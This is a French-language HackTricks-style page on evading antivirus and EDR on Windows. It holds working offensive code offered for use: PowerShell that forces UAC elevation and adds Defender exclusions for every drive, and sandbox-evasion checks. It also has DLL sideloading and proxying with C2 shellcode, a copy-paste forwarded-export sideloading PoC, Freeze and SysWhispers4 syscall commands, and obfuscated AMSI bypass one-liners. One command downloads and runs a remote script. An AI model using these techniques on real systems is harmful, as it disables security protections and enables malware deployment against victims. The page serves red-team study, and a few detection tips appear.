# <span class="translation-source-anchor" id="antivirus-av-bypass"></span>Contournement des antivirus (AV)

{{#include ../banners/hacktricks-training.md}}

**Cette page a été initialement rédigée par** [**@m2rc_p**](https://twitter.com/m2rc_p)!

## <span class="translation-source-anchor" id="stop-defender"></span>Arrêter Defender

- [defendnot](https://github.com/es3n1n/defendnot) : un outil pour empêcher Windows Defender de fonctionner.
- [no-defender](https://github.com/es3n1n/no-defender) : un outil pour empêcher Windows Defender de fonctionner en simulant la présence d’un autre antivirus.
- [Désactiver Defender si vous êtes administrateur](basic-powershell-for-pentesters/README.md)

### <span class="translation-source-anchor" id="installer-style-uac-bait-before-tampering-with-defender"></span>Le leurre UAC de type installateur avant la neutralisation de Defender

Les chargeurs publics déguisés en cheats de jeu sont souvent distribués sous forme d’installateurs Node.js/Nexe non signés qui **demandent d’abord à l’utilisateur une élévation de privilèges** , puis neutralisent Defender. Le processus est simple :

1. Vérifier si le contexte est administrateur avec `net session`. Cette commande ne réussit que si l’appelant dispose des droits d’administrateur ; un échec indique donc que le chargeur s’exécute en tant qu’utilisateur standard.
2. Se relancer immédiatement avec le verbe `RunAs` pour déclencher l’invite de consentement UAC attendue, tout en conservant la ligne de commande d’origine.

```powershell
if (-not (net session 2>$null)) {
    powershell -WindowStyle Hidden -Command "Start-Process cmd.exe -Verb RunAs -WindowStyle Hidden -ArgumentList '/c ""`<path_to_loader`>""'"
    exit
}
```

Les victimes pensent déjà installer un logiciel « cracké », elles acceptent donc généralement l’invite, ce qui permet au logiciel malveillant d’obtenir les droits nécessaires pour modifier la stratégie de Defender.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="blanket-mppreference-exclusions-for-every-drive-letter"></span>Exclusions `MpPreference` globales pour chaque lettre de lecteur

Une fois les privilèges élevés, les chaînes de type GachiLoader maximisent les angles morts de Defender au lieu d’arrêter directement le service. Le chargeur tue d’abord le processus de surveillance de l’interface graphique (`taskkill /F /IM SecHealthUI.exe`), puis ajoute des **exclusions extrêmement larges** afin que chaque profil utilisateur, répertoire système et disque amovible échappe à l’analyse :

```powershell
$targets = @('C:\Users\', 'C:\ProgramData\', 'C:\Windows\')
Get-PSDrive -PSProvider FileSystem | ForEach-Object { $targets += $_.Root }
$targets | Sort-Object -Unique | ForEach-Object { Add-MpPreference -ExclusionPath $_ }
Add-MpPreference -ExclusionExtension '.sys'
```

Observations clés :

- La boucle parcourt tous les systèmes de fichiers montés (D:\, E:\, clés USB, etc.), de sorte que **toute charge utile déposée ultérieurement, où que ce soit sur le disque, est ignorée**.
- L’exclusion de l’extension `.sys` est préventive : les attaquants se réservent la possibilité de charger ultérieurement des pilotes non signés sans avoir à toucher de nouveau à Defender.
- Toutes les modifications sont enregistrées sous `HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions`, ce qui permet aux étapes suivantes de confirmer la persistance des exclusions ou de les étendre sans déclencher à nouveau l’UAC.

Comme aucun service Defender n’est arrêté, les contrôles d’intégrité naïfs continuent d’indiquer que « l’antivirus est actif », alors que l’analyse en temps réel ne vérifie jamais ces chemins.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="av-evasion-methodology"></span>**Méthodologie d’évasion des antivirus**

Aujourd’hui, les antivirus utilisent différentes méthodes pour déterminer si un fichier est malveillant ou non : la détection statique, l’analyse dynamique et, pour les EDR les plus avancés, l’analyse comportementale.

### <span class="translation-source-anchor" id="static-detection"></span>**Détection statique**

La détection statique consiste à repérer des chaînes malveillantes connues ou des séquences d’octets dans un binaire ou un script, ainsi qu’à extraire des informations du fichier lui-même (par exemple, sa description, le nom de l’entreprise, les signatures numériques, l’icône, la somme de contrôle, etc.). Cela signifie que l’utilisation d’outils publics connus peut vous faire repérer plus facilement, car ils ont probablement déjà été analysés et signalés comme malveillants. Il existe plusieurs façons de contourner ce type de détection :

- **Chiffrement**

Si vous chiffrez le binaire, les antivirus ne pourront pas détecter votre programme, mais vous aurez besoin d'une sorte de chargeur pour le déchiffrer et l'exécuter en mémoire.

- **Obfuscation**

Parfois, il suffit de modifier certaines chaînes dans votre binaire ou votre script pour qu'il échappe à la détection antivirus, mais cela peut prendre du temps selon ce que vous cherchez à obfusquer.

- **Outils personnalisés**

Si vous développez vos propres outils, il n'y aura aucune signature malveillante connue, mais cela demande beaucoup de temps et d'efforts.

> [!TIP]
> Un bon moyen de vérifier la détection statique de Windows Defender est d'utiliser [ThreatCheck](https://github.com/rasta-mouse/ThreatCheck). Cet outil divise essentiellement le fichier en plusieurs segments, puis demande à Defender d'analyser chacun d'eux individuellement. Il peut ainsi vous indiquer précisément quelles chaînes ou quels octets de votre binaire sont signalés.

Je vous recommande vivement de consulter cette [playlist YouTube](https://www.youtube.com/playlist?list=PLj05gPj8rk_pkb12mDe4PgYZ5qPxhGKGf) sur les techniques pratiques d'évasion des antivirus.

### <span class="translation-source-anchor" id="offline-pe-feature-tests-for-static-classifiers"></span>Tests hors ligne des caractéristiques PE pour les classificateurs statiques

Les octets de charge utile compressés ou chiffrés ne constituent qu'une seule des entrées d'un classificateur statique. EMBER2024 extrait les caractéristiques PE, notamment les importations, les exportations, les sections, les en-têtes et les données Authenticode.<sup>[[48]](#references)</sup> Lors d'une expérience sur un chargeur, l'ajout de 141 importations d'apparence anodine a réduit de 93 % le score de malveillance d'EMBER2024, tandis que les importations associées aux logiciels malveillants l'ont augmenté. Il s'agit d'un résultat obtenu avec ce modèle et ces échantillons, et non d'une méthode fiable pour contourner un produit antivirus/EDR particulier.<sup>[[50]](#references)</sup>

Pour tester un chargeur dans un cadre autorisé, gardez la charge utile et le chemin d'exécution constants, ne modifiez qu'une seule variable de compilation prévue par variante, puis comparez les scores hors ligne. Examinez les caractéristiques PE obtenues, car une modification de compilation peut affecter plusieurs groupes de caractéristiques.<sup>[[49]](#references)[[50]](#references)</sup> Pour conserver les importations prévues dans l'IAT, appelez les API Win32 choisies depuis du code accessible. Faites varier la sélection et répartissez les points d'appel entre les compilations au lieu de créer une fonction de camouflage fixe qui pourrait devenir une signature. L'expérience a également fait état de scores plus faibles avec une signature de code valide, des entrées d'exportation et davantage de fonctions augmentant la taille de `.pdata` ; les signatures non valides ont eu peu d'effet, et l'effet sur `.pdata` était faible.<sup>[[50]](#references)</sup>

Le paquet `thrember` fournit l'extraction de caractéristiques et des modèles de référence. Après l'installation, utilisez `thrember.download_models("models")` avec un répertoire `models` déjà existant, puis lancez le système de notation depuis son répertoire parent : la fonction de téléchargement modifie le répertoire de travail courant. Le classificateur PE peut évaluer un répertoire de compilations sans les envoyer à un service d'analyse :<sup>[[48]](#references)</sup>

```python
from pathlib import Path
import lightgbm as lgb
import thrember

model = lgb.Booster(model_file="models/EMBER2024_PE.model")
for sample in sorted(Path("builds").glob("*.exe")):
    print(sample, thrember.predict_sample(model, sample.read_bytes()))
```

Conservez les versions du modèle et de l'extracteur de caractéristiques pendant toute la comparaison. Un score hors ligne plus faible montre uniquement comment ce classificateur réagit au binaire modifié ; il ne prouve pas qu'il échappe à l'analyse comportementale, à l'émulation, ni au modèle différent d'un fournisseur.<sup>[[49]](#references)[[50]](#references)</sup> Pour la [polymorphie à chaque compilation et le camouflage du binaire externe dans les charges utiles virtualisées](virtualized-payload-execution.md#camouflaging-the-outer-go-executable), consultez le modèle d'exécution distinct.

### <span class="translation-source-anchor" id="dynamic-analysis"></span>**Analyse dynamique**

L’analyse dynamique consiste à faire exécuter votre binaire par l’antivirus dans un bac à sable et à surveiller toute activité malveillante (par exemple, tenter de déchiffrer et de lire les mots de passe de votre navigateur, effectuer un minidump de LSASS, etc.). Cette étape peut être un peu plus délicate, mais voici quelques méthodes pour échapper aux bacs à sable.

- **Temporiser avant l’exécution** Selon son implémentation, cette méthode peut être très efficace pour contourner l’analyse dynamique de l’antivirus. Les antivirus disposent de très peu de temps pour analyser les fichiers sans interrompre le travail de l’utilisateur ; de longues temporisations peuvent donc perturber l’analyse des binaires. Le problème, c’est que de nombreux bacs à sable d’antivirus peuvent simplement ignorer la temporisation, selon leur implémentation.
- **Vérifier les ressources de la machine** En général, les bacs à sable disposent de très peu de ressources (par exemple, < 2 Go de RAM), sans quoi ils risqueraient de ralentir la machine de l’utilisateur. Vous pouvez aussi faire preuve de beaucoup de créativité : vérifier la température du processeur ou même la vitesse des ventilateurs, par exemple. Tout n’est pas forcément implémenté dans le bac à sable.
- **Vérifications propres à la machine** Si vous souhaitez cibler un utilisateur dont le poste de travail est joint au domaine « contoso.local », vous pouvez vérifier le domaine de l’ordinateur pour voir s’il correspond à celui que vous avez spécifié. Dans le cas contraire, vous pouvez faire quitter votre programme.

Il se trouve que le nom de l’ordinateur du bac à sable de Microsoft Defender est HAL9TH. Vous pouvez donc vérifier le nom de l’ordinateur dans votre logiciel malveillant avant son déclenchement : s’il correspond à HAL9TH, cela signifie que vous êtes dans le bac à sable de Defender et vous pouvez alors faire quitter votre programme.

<figure><img src="../images/image (209).png" alt=""><figcaption><p>source : <a href="https://youtu.be/StSLxFbVz0M?t=1439">https://youtu.be/StSLxFbVz0M?t=1439</a></p></figcaption></figure>

Quelques autres excellents conseils de [@mgeeky](https://twitter.com/mariuszbit) pour contrer les bacs à sable

<figure><img src="../images/image (248).png" alt=""><figcaption><p><a href="https://discord.com/servers/red-team-vx-community-1012733841229746240">Discord Red Team VX</a> canal #malware-dev</p></figcaption></figure>

Comme nous l’avons déjà dit dans cet article, les **outils publics** finiront par **être détectés**. Vous devriez donc vous poser la question suivante :

Par exemple, si vous voulez extraire LSASS, **avez-vous vraiment besoin d’utiliser mimikatz** ? Ou pourriez-vous utiliser un autre projet, moins connu, qui extrait également LSASS ?

La bonne réponse est probablement la deuxième option. Prenons mimikatz : c’est probablement l’un des logiciels malveillants les plus signalés par les antivirus et les EDR, si ce n’est le plus signalé. Le projet en lui-même est génial, mais il est aussi cauchemardesque à utiliser pour contourner les antivirus. Cherchez donc des solutions de remplacement pour atteindre votre objectif.

> [!TIP]
> Lorsque vous modifiez vos charges utiles pour échapper à la détection, veillez à **désactiver l’envoi automatique d’échantillons** dans Defender et, sérieusement, **N’ENVOYEZ PAS VOTRE FICHIER SUR VIRUSTOTAL** si vous voulez échapper à la détection à long terme. Si vous voulez vérifier si un antivirus particulier détecte votre charge utile, installez-le sur une machine virtuelle, essayez de désactiver l’envoi automatique d’échantillons, puis testez-la jusqu’à ce que le résultat vous convienne.

## <span class="translation-source-anchor" id="exes-vs-dlls"></span>EXE ou DLL

Dans la mesure du possible, **privilégiez toujours les DLL pour échapper à la détection**. D’après mon expérience, les fichiers DLL sont généralement **beaucoup moins détectés** et analysés. C’est donc une astuce très simple pour éviter la détection dans certains cas (si votre charge utile peut bien sûr s’exécuter en tant que DLL).

Comme le montre cette image, une charge utile DLL de Havoc obtient un taux de détection de 4/26 sur antiscan.me, tandis que la charge utile EXE obtient un taux de 7/26.

<figure><img src="../images/image (1130).png" alt=""><figcaption><p>Comparaison sur antiscan.me d’une charge utile EXE Havoc classique et d’une DLL Havoc classique</p></figcaption></figure>

Nous allons maintenant présenter quelques astuces que vous pouvez utiliser avec les fichiers DLL pour être beaucoup plus discret.

## <span class="translation-source-anchor" id="dll-sideloading--proxying"></span>Chargement latéral et proxy de DLL

Le **chargement latéral de DLL** tire parti de l’ordre de recherche des DLL utilisé par le chargeur en plaçant l’application victime et la ou les charges utiles malveillantes côte à côte.

Vous pouvez rechercher les programmes vulnérables au chargement latéral de DLL à l’aide de [Siofra](https://github.com/Cybereason/siofra) et du script PowerShell suivant :

```bash
Get-ChildItem -Path "C:\Program Files\" -Filter *.exe -Recurse -File -Name| ForEach-Object {
    $binarytoCheck = "C:\Program Files\" + $_
    C:\Users\user\Desktop\Siofra64.exe --mode file-scan --enum-dependency --dll-hijack -f $binarytoCheck
}
```

Cette commande affichera la liste des programmes susceptibles au détournement de DLL dans « C:\Program Files\\ » ainsi que les fichiers DLL qu’ils tentent de charger.

Je vous recommande vivement d’**explorer vous-même les programmes vulnérables au détournement et au sideloading de DLL** : cette technique est assez furtive lorsqu’elle est bien exécutée, mais si vous utilisez des programmes de sideloading de DLL connus du public, vous risquez de vous faire repérer facilement.

Il ne suffit pas de placer une DLL malveillante portant le nom d’une DLL que le programme s’attend à charger pour exécuter votre charge utile : le programme s’attend à trouver des fonctions spécifiques dans cette DLL. Pour résoudre ce problème, nous allons utiliser une autre technique appelée **proxying/transfert de DLL**.

Le **proxying de DLL** transfère vers la DLL d’origine les appels qu’un programme effectue à la DLL proxy (et malveillante), préservant ainsi le fonctionnement du programme tout en permettant l’exécution de votre charge utile.

J’utiliserai le projet [SharpDLLProxy](https://github.com/Flangvik/SharpDllProxy) de [@flangvik](https://twitter.com/Flangvik/)

Voici les étapes que j’ai suivies :

```
1. Find an application vulnerable to DLL Sideloading (siofra or using Process Hacker)
2. Generate some shellcode (I used Havoc C2)
3. (Optional) Encode your shellcode using Shikata Ga Nai (https://github.com/EgeBalci/sgn)
4. Use SharpDLLProxy to create the proxy dll (.\SharpDllProxy.exe --dll .\mimeTools.dll --payload .\demon.bin)
```

La dernière commande nous donnera deux fichiers : un modèle de code source de DLL et la DLL d’origine renommée.

<figure><img src="../images/sharpdllproxy.gif" alt=""><figcaption></figcaption></figure>

```
5. Create a new visual studio project (C++ DLL), paste the code generated by SharpDLLProxy (Under output_dllname/dllname_pragma.c) and compile. Now you should have a proxy dll which will load the shellcode you've specified and also forward any calls to the original DLL.
```

Voici les résultats :

<figure><img src="../images/dll_sideloading_demo.gif" alt=""><figcaption></figcaption></figure>

Notre shellcode (encodé avec [SGN](https://github.com/EgeBalci/sgn)) et la DLL proxy ont tous deux un taux de détection de 0/26 sur [antiscan.me](https://antiscan.me)! J’appellerais ça une réussite.

<figure><img src="../images/image (193).png" alt=""><figcaption></figcaption></figure>

> [!TIP]
> Je vous **recommande vivement** de regarder le [VOD Twitch de S3cur3Th1sSh1t](https://www.twitch.tv/videos/1644171543) sur le sideloading de DLL, ainsi que la [vidéo d’ippsec](https://www.youtube.com/watch?v=3eROsG_WNpE), pour approfondir ce dont nous avons parlé.

### <span class="translation-source-anchor" id="abusing-forwarded-exports-forwardsideloading"></span>Abus des exports transférés (ForwardSideLoading)

Les modules PE Windows peuvent exporter des fonctions qui sont en réalité des « redirecteurs » : au lieu de pointer vers du code, l’entrée d’exportation contient une chaîne ASCII de la forme `TargetDll.TargetFunc`. Lorsqu’un appelant résout l’exportation, le chargeur Windows va :

- Charger `TargetDll` si elle ne l’est pas déjà
- Résoudre `TargetFunc` à partir de celle-ci

Comportements clés à comprendre :
- Si `TargetDll` est une KnownDLL, elle est fournie depuis l’espace de noms protégé KnownDLLs (par exemple, ntdll, kernelbase, ole32).<sup>[[15]](#references)</sup>
- Si `TargetDll` n’est pas une KnownDLL, l’ordre normal de recherche des DLL est utilisé, lequel inclut le répertoire du module qui effectue la résolution du transfert.

Cela permet une primitive indirecte de sideloading : trouver une DLL signée qui exporte une fonction redirigée vers un nom de module qui n’est pas une KnownDLL, puis placer dans le même répertoire une DLL contrôlée par l’attaquant et portant exactement le nom du module cible du transfert. Lorsque l’exportation transférée est appelée, le chargeur résout le transfert et charge votre DLL depuis le même répertoire, exécutant ainsi votre DllMain.<sup>[[13]](#references)</sup>

Exemple observé sous Windows 11 :

```
keyiso.dll KeyIsoSetAuditingInterface -> NCRYPTPROV.SetAuditingInterface
```

`NCRYPTPROV.dll` n’est pas une KnownDLL ; elle est donc résolue selon l’ordre normal de recherche.

PoC (copier-coller) :
1) Copiez la DLL système signée dans un dossier accessible en écriture
```
copy C:\Windows\System32\keyiso.dll C:\test\
```
2) Déposez une DLL `NCRYPTPROV.dll` malveillante dans le même dossier. Un DllMain minimal suffit pour obtenir l’exécution de code ; il n’est pas nécessaire d’implémenter la fonction transférée pour déclencher DllMain.
```c
// x64: x86_64-w64-mingw32-gcc -shared -o NCRYPTPROV.dll ncryptprov.c
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE hinst, DWORD reason, LPVOID reserved){
    if (reason == DLL_PROCESS_ATTACH){
        HANDLE h = CreateFileA("C\\\\test\\\\DLLMain_64_DLL_PROCESS_ATTACH.txt", GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
        if(h!=INVALID_HANDLE_VALUE){ const char *m = "hello"; DWORD w; WriteFile(h,m,5,&w,NULL); CloseHandle(h);}        
    }
    return TRUE;
}
```
3) Déclencher le transfert avec un LOLBin signé :
```
rundll32.exe C:\test\keyiso.dll, KeyIsoSetAuditingInterface
```

Comportement observé :
- rundll32 (signé) charge le fichier side-by-side `keyiso.dll` (signé)
- Lors de la résolution de `KeyIsoSetAuditingInterface`, le chargeur suit le transfert vers `NCRYPTPROV.SetAuditingInterface`
- Le chargeur charge ensuite `NCRYPTPROV.dll` depuis `C:\test` et exécute son `DllMain`
- Si `SetAuditingInterface` n’est pas implémentée, une erreur « API manquante » ne s’affichera qu’après l’exécution de `DllMain`

Conseils pour la recherche :
- Concentrez-vous sur les exports redirigés dont le module cible n’est pas une KnownDLL. Les KnownDLL sont répertoriées sous `HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs`.
- Vous pouvez énumérer les exports redirigés à l’aide d’outils tels que :
```
dumpbin /exports C:\Windows\System32\keyiso.dll
# forwarders appear with a forwarder string e.g., NCRYPTPROV.SetAuditingInterface
```
- Consultez l’inventaire des redirections de Windows 11 pour rechercher des candidats : https://hexacorn.com/d/apis_fwd.txt<sup>[[14]](#references)</sup>

Pistes de détection et de défense :
- Surveillez les LOLBins (par ex., rundll32.exe) qui chargent des DLL signées depuis des chemins non système, puis chargent des fichiers non-KnownDLL portant le même nom de base depuis ce répertoire.
- Déclenchez une alerte sur les chaînes de processus/modules telles que : `rundll32.exe` → `keyiso.dll` non système → `NCRYPTPROV.dll` dans des chemins accessibles en écriture par l’utilisateur
- Appliquez des politiques d’intégrité du code (WDAC/AppLocker) et interdisez les droits d’écriture et d’exécution dans les répertoires des applications

## <span class="translation-source-anchor" id="freeze"></span>[**Geler**](https://github.com/optiv/Freeze)

`Freeze is a payload toolkit for bypassing EDRs using suspended processes, direct syscalls, and alternative execution methods`

Vous pouvez utiliser Freeze pour charger et exécuter votre shellcode de manière furtive.

```
Git clone the Freeze repo and build it (git clone https://github.com/optiv/Freeze.git && cd Freeze && go build Freeze.go)
1. Generate some shellcode, in this case I used Havoc C2.
2. ./Freeze -I demon.bin -encrypt -O demon.exe
3. Profit, no alerts from defender
```

<figure><img src="../images/freeze_demo_hacktricks.gif" alt=""><figcaption></figcaption></figure>

> [!TIP]
> L’évasion est un jeu du chat et de la souris : ce qui fonctionne aujourd’hui peut être détecté demain. Ne comptez donc jamais sur un seul outil ; si possible, essayez d’enchaîner plusieurs techniques d’évasion.

## <span class="translation-source-anchor" id="directindirect-syscalls--ssn-resolution-syswhispers4"></span>Appels système directs/indirects et résolution des SSN (SysWhispers4)

Les EDR placent souvent des **hooks inline en mode utilisateur** sur les stubs d’appels système de `ntdll.dll`. Pour contourner ces hooks, vous pouvez générer des stubs d’appels système **directs** ou **indirects** qui chargent le **SSN** (System Service Number) correct et passent en mode noyau sans exécuter le point d’entrée de l’export intercepté.<sup>[[32]](#references)</sup>

**Options d’appel :**
- **Direct (intégré)** : émettre une instruction `syscall`/`sysenter`/`SVC #0` dans le stub généré (sans accès à un export de `ntdll`).
- **Indirect** : effectuer un saut vers un gadget `syscall` existant dans `ntdll` afin que la transition vers le noyau semble provenir de `ntdll` (utile pour contourner les détections heuristiques) ; le mode **indirect randomisé** choisit un gadget dans un ensemble à chaque appel.
- **Recherche d’egg** : éviter d’intégrer sur le disque la séquence d’opcodes statique `0F 05` ; résoudre une séquence d’appel système au moment de l’exécution.

**Stratégies de résolution des SSN résistantes aux hooks :**
- **FreshyCalls (tri par adresse virtuelle)** : déduire les SSN en triant les stubs d’appels système par adresse virtuelle plutôt qu’en lisant leurs octets.
- **SyscallsFromDisk** : mapper une version propre de `\KnownDlls\ntdll.dll`, lire les SSN dans son `.text`, puis la démapper (contourne tous les hooks en mémoire).
- **RecycledGate** : combiner la déduction des SSN par tri des adresses virtuelles avec la validation des opcodes lorsque le stub est intact ; en cas de hook, revenir à la déduction par adresse virtuelle.
- **Point d’arrêt matériel** : définir DR0 sur l’instruction `syscall` et utiliser un VEH pour capturer le SSN depuis `EAX` à l’exécution, sans analyser les octets interceptés.

Exemple d’utilisation de SysWhispers4 :
```bash
# Indirect syscalls + hook-resistant resolution
python syswhispers.py --preset injection --method indirect --resolve recycled

# Resolve SSNs from a clean on-disk ntdll
python syswhispers.py --preset injection --method indirect --resolve from_disk --unhook-ntdll

# Hardware breakpoint SSN extraction
python syswhispers.py --functions NtAllocateVirtualMemory,NtCreateThreadEx --resolve hw_breakpoint
```

Lors de l’analyse des exports d’appels système x64 de `ntdll` intacts pour obtenir un SSN, accepter à la fois `4C 8B D1 B8` (`mov r10, rcx; mov eax, imm32`) et la même séquence précédée de `F3 0F 1E FA` (`endbr64`). Cette dernière est un stub préfixé par CET : un analyseur qui suppose que le SSN se trouve toujours à un décalage fixe ne le détectera pas. Si l’initialisation des appels système indirects échoue et que le chargeur revient à `GetProcAddress`, les appels via ces exports peuvent de nouveau rencontrer des hooks en mode utilisateur.<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="alternate-syscall-exports-in-tprtdlldll"></span>Exports d’appels système alternatifs dans `tprtdll.dll`

Le projet indique que `tprtdll.dll` est une DLL signée par Microsoft, présente dans `C:\Windows\System32\` sur Windows 11 build 26100 et les versions ultérieures. Elle possède des adresses de code distinctes de celles de `ntdll.dll` ; un hook qui ne modifie que le point d’entrée d’un appel système de `ntdll` ne modifie donc pas le stub correspondant de `tprtdll`. Contrairement aux méthodes de résolution des SSN ci-dessus, cette approche charge `tprtdll.dll` et appelle directement un export `Nt*` ou `Zw*` disponible via `GetProcAddress`. Vérifiez que la DLL et les exports requis existent, et utilisez les prototypes de fonctions NT appropriés.<sup>[[55]](#references)</sup>

La preuve de concept d’injection dans le processus lui-même utilise `tprtdll!NtAllocateVirtualMemoryEx` pour allouer de la mémoire RW, copie des octets avec `memcpy`, puis passe la région en RX avec `tprtdll!ZwProtectVirtualMemory`, et démarre un thread avec `tprtdll!RtlCreateUserThread`.<sup>[[56]](#references)</sup> La variante interprocessus nécessite un handle accessible vers le processus cible et utilise `WriteProcessMemory` pour la copie.<sup>[[57]](#references)</sup> L’inventaire des exports du projet ne contient pas `NtOpenProcess`, `NtWriteVirtualMemory` ni `NtCreateThreadEx` ; toutes les opérations d’injection ne peuvent donc pas utiliser un export alternatif.<sup>[[55]](#references)</sup>

La preuve de concept ne démontre pas que `RtlCreateUserThread` est un stub d’appel système direct, ni que ses appels internes évitent les hooks de `ntdll` simplement parce que l’export a été résolu depuis `tprtdll`.<sup>[[56]](#references)</sup> L’ exemple interprocessus intègre également les adresses de `WinExec` et `ExitThread` résolues dans le processus injecteur ; ces adresses doivent être valides dans le processus cible pour que la charge utile de l’exemple fonctionne.<sup>[[57]](#references)</sup>

Cela contourne uniquement les hooks limités aux exports correspondants de `ntdll` ; cela ne dissimule pas les appels système à la surveillance au niveau du noyau.<sup>[[55]](#references)</sup> Pour une méthode d’injection qui évite plutôt les écritures à distance et la création de nouveaux threads, consultez [Usurpation du nom de thread et détournement d’un thread en attente](windows-process-injection-thread-name-calling-waiting-thread-hijacking.md).

## <span class="translation-source-anchor" id="amsi-anti-malware-scan-interface"></span>AMSI (interface d’analyse anti-logiciels malveillants)

AMSI a été créé pour empêcher les « [logiciels malveillants sans fichier](https://en.wikipedia.org/wiki/Fileless_malware) ». Au départ, les antivirus ne pouvaient analyser que les **fichiers sur le disque** ; il suffisait donc d’exécuter des charges utiles **directement en mémoire** pour que l’antivirus ne puisse rien faire pour les empêcher, faute de visibilité suffisante.

La fonctionnalité AMSI est intégrée aux composants Windows suivants.

- Contrôle de compte d’utilisateur, ou UAC (élévation des privilèges lors de l’installation d’un fichier EXE, COM, MSI ou ActiveX)
- PowerShell (scripts, utilisation interactive et évaluation dynamique de code)
- Windows Script Host (wscript.exe et cscript.exe)
- JavaScript et VBScript
- Macros VBA d’Office

Cela permet aux solutions antivirus d’inspecter le comportement des scripts en exposant leur contenu sous une forme à la fois non chiffrée et non obfusquée.

L’exécution de `IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Recon/PowerView.ps1')` générera l’alerte suivante dans Windows Defender.

<figure><img src="../images/image (1135).png" alt=""><figcaption></figcaption></figure>

Remarquez qu’il ajoute `amsi:`, puis le chemin vers l’exécutable depuis lequel le script a été lancé, en l’occurrence powershell.exe

Nous n’avons déposé aucun fichier sur le disque, mais nous nous sommes tout de même fait détecter en mémoire par AMSI.

De plus, à partir de **.NET 4.8**, le code C# est également soumis à AMSI. Cela concerne même `Assembly.Load(byte[])` pour le chargement de code exécuté en mémoire. C’est pourquoi il est recommandé d’utiliser des versions antérieures de .NET (comme la 4.7.2 ou une version inférieure) pour l’exécution en mémoire si vous souhaitez échapper à AMSI.

Il existe plusieurs façons de contourner AMSI :

- **Obfuscation**

Comme AMSI s’appuie principalement sur des détections statiques, modifier les scripts que vous essayez de charger peut donc être un bon moyen d’échapper à la détection.

Cependant, AMSI est capable de désobfusquer les scripts, même s’ils comportent plusieurs couches d’obfuscation ; cette méthode peut donc être une mauvaise option selon la façon dont elle est mise en œuvre. Il n’est donc pas si simple d’échapper à la détection. Toutefois, il suffit parfois de modifier quelques noms de variables pour s’en sortir ; tout dépend donc du degré auquel un élément a été signalé.

- **Contournement d’AMSI**

AMSI étant implémenté par le chargement d’une DLL dans le processus powershell (ainsi que cscript.exe, wscript.exe, etc.), il est facile de la falsifier, même avec un compte utilisateur sans privilèges. En raison de cette faille dans l’implémentation d’AMSI, des chercheurs ont découvert plusieurs moyens d’échapper à son analyse.

**Provoquer une erreur**

Faire échouer l’initialisation d’AMSI (amsiInitFailed) empêchera le lancement de toute analyse pour le processus en cours. Cette technique a été révélée à l’origine par [Matt Graeber](https://twitter.com/mattifestation), et Microsoft a développé une signature pour en empêcher l’utilisation à grande échelle.

```bash
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
```

Il a suffi d’une seule ligne de code PowerShell pour rendre AMSI inutilisable dans le processus PowerShell en cours. Cette ligne a bien sûr été signalée par AMSI lui-même ; il faut donc la modifier pour utiliser cette technique.

Voici un contournement d’AMSI modifié que j’ai repris de ce [Gist GitHub](https://gist.github.com/r00t-3xp10it/a0c6a368769eec3d3255d4814802b5db).

```bash
Try{#Ams1 bypass technic nº 2
      $Xdatabase = 'Utils';$Homedrive = 'si'
      $ComponentDeviceId = "N`onP" + "ubl`ic" -join ''
      $DiskMgr = 'Syst+@.MÂ£nÂ£g' + 'e@+nt.Auto@' + 'Â£tion.A' -join ''
      $fdx = '@ms' + 'Â£InÂ£' + 'tF@Â£' + 'l+d' -Join '';Start-Sleep -Milliseconds 300
      $CleanUp = $DiskMgr.Replace('@','m').Replace('Â£','a').Replace('+','e')
      $Rawdata = $fdx.Replace('@','a').Replace('Â£','i').Replace('+','e')
      $SDcleanup = [Ref].Assembly.GetType(('{0}m{1}{2}' -f $CleanUp,$Homedrive,$Xdatabase))
      $Spotfix = $SDcleanup.GetField($Rawdata,"$ComponentDeviceId,Static")
      $Spotfix.SetValue($null,$true)
   }Catch{Throw $_}
```

Gardez à l’esprit que cette méthode sera probablement signalée dès la publication de cet article ; vous ne devriez donc publier aucun code si vous comptez rester indétecté.

**Modification de la mémoire**

Cette technique a été découverte initialement par [@RastaMouse](https://twitter.com/_RastaMouse/) et consiste à trouver l’adresse de la fonction "AmsiScanBuffer" dans amsi.dll (chargée d’analyser les entrées fournies par l’utilisateur) et à la remplacer par des instructions lui faisant renvoyer le code E_INVALIDARG. Ainsi, le résultat de l’analyse réelle renverra 0, ce qui sera interprété comme un résultat propre.

> [!TIP]
> Veuillez lire [https://rastamouse.me/memory-patching-amsi-bypass/](https://rastamouse.me/memory-patching-amsi-bypass/) pour une explication plus détaillée.

Il existe également de nombreuses autres techniques permettant de contourner AMSI avec PowerShell. Consultez [**cette page**](basic-powershell-for-pentesters/index.html#amsi-bypass) et [**ce dépôt**](https://github.com/S3cur3Th1sSh1t/Amsi-Bypass-Powershell) pour en savoir plus.

### <span class="translation-source-anchor" id="powershell-scriptblock-smuggling-via-mismatched-ast-nodes"></span>Dissimulation de ScriptBlock PowerShell au moyen de nœuds AST incompatibles

Un `ScriptBlockAst` PowerShell peut combiner l’**étendue source** d’un bloc analysé avec le **`EndBlock` exécutable** d’un autre.<sup>[[58]](#references)[[59]](#references)</sup> AMSI et la journalisation des blocs de script peuvent recevoir l’étendue bénigne tandis que PowerShell compile les instructions substituées.<sup>[[58]](#references)</sup> Contrairement aux correctifs `amsi.dll` ci-dessus, cela ne modifie pas AMSI.<sup>[[58]](#references)</sup> L’incompatibilité concerne le bloc de script conçu à cet effet, et non les scripts ultérieurs exécutés dans le processus.<sup>[[58]](#references)</sup>

L’exemple inoffensif suivant crée cette incompatibilité et exécute le résultat. L’étendue indique `Hello` ; le bloc de fin copié exécute plutôt `World`.<sup>[[59]](#references)</sup>

```powershell
$shown = [ScriptBlock]::Create("Write-Output 'Hello'").Ast
$run = [ScriptBlock]::Create("Write-Output 'World'").Ast
$ast = [System.Management.Automation.Language.ScriptBlockAst]::new(
    $shown.Extent, $null, $null, $null, $run.EndBlock.Copy(), $null)
$sb = $ast.GetScriptBlock()
& $sb
```

